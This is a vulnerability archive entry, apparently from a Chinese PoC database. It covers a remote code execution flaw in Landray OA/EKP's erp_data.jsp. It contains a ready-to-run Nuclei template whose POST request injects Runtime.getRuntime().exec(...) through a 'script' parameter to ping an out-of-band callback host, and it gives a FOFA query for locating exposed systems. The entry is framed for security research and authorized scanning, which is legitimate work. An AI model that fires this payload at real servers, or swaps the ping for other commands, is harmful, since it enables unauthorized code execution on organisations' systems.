---
title: 'landray-oa-erp-data-rce: Landray-OA - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/landray-oa-erp-data-rce.yaml
biupoc_url: https://poc.biu.life/ti/X1nGnSbFHqRnx4NTcqiNB5y1ZfDpMk1R6XFO4MaMylZuzi9rClr_OjBTL4InI84_pRTjjAiHCmu_HtHXjNyVpO2c_9dLLxfrcRMTIB65
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7993
- https://s4e.io/tools/landray-oa-remote-code-execution
- https://github.com/west9b/Landray-OA-RCE
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0712.html/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# landray-oa-erp-data-rce: Landray-OA - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X1nGnSbFHqRnx4NTcqiNB5y1ZfDpMk1R6XFO4MaMylZuzi9rClr_OjBTL4InI84_pRTjjAiHCmu_HtHXjNyVpO2c_9dLLxfrcRMTIB65) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray-OA `erp_data.jsp` is vulnerable to remote code execution vulnerability.

## PoC

```yaml
id: landray-oa-erp-data-rce

info:
  name: Landray-OA - Remote Code Execution
  author: SleepingBag945
  severity: critical
  description: |
    Landray-OA `erp_data.jsp` is vulnerable to remote code execution vulnerability.
  reference:
    - https://cn-sec.com/archives/1249492.html
    - https://github.com/ax1sX/SecurityList/blob/main/Java_OA/LandrayEkpAudit.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="Landray-OA系统"
  tags: landray,rce,vuln

http:
  - raw:
      - |
        POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        var={"body":{"file":"/tic/core/resource/js/erp_data.jsp"}}&erpServcieName=sysFormulaValidate&script=Runtime.getRuntime().exec("ping -c 4 {{interactsh-url}}");

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - '{"message":"'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402206d54faaf44dddcd9ee0917ffa29497eac5f0ed50e989c8cacc62c78996ac7d7202207d90077b8efac7004c2f35277b9aad30a6b4739d63b2ef6d54604940ed206118:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_landray-oa-erp-data-rce-landray-oa-remote-code-execution.yaml`](../../pocs/2025/2025_landray-oa-erp-data-rce-landray-oa-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/landray-oa-erp-data-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7993
- https://s4e.io/tools/landray-oa-remote-code-execution
- https://github.com/west9b/Landray-OA-RCE
- https://advisories.checkpoint.com/defense/advisories/public/2024/cpai-2024-0712.html/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
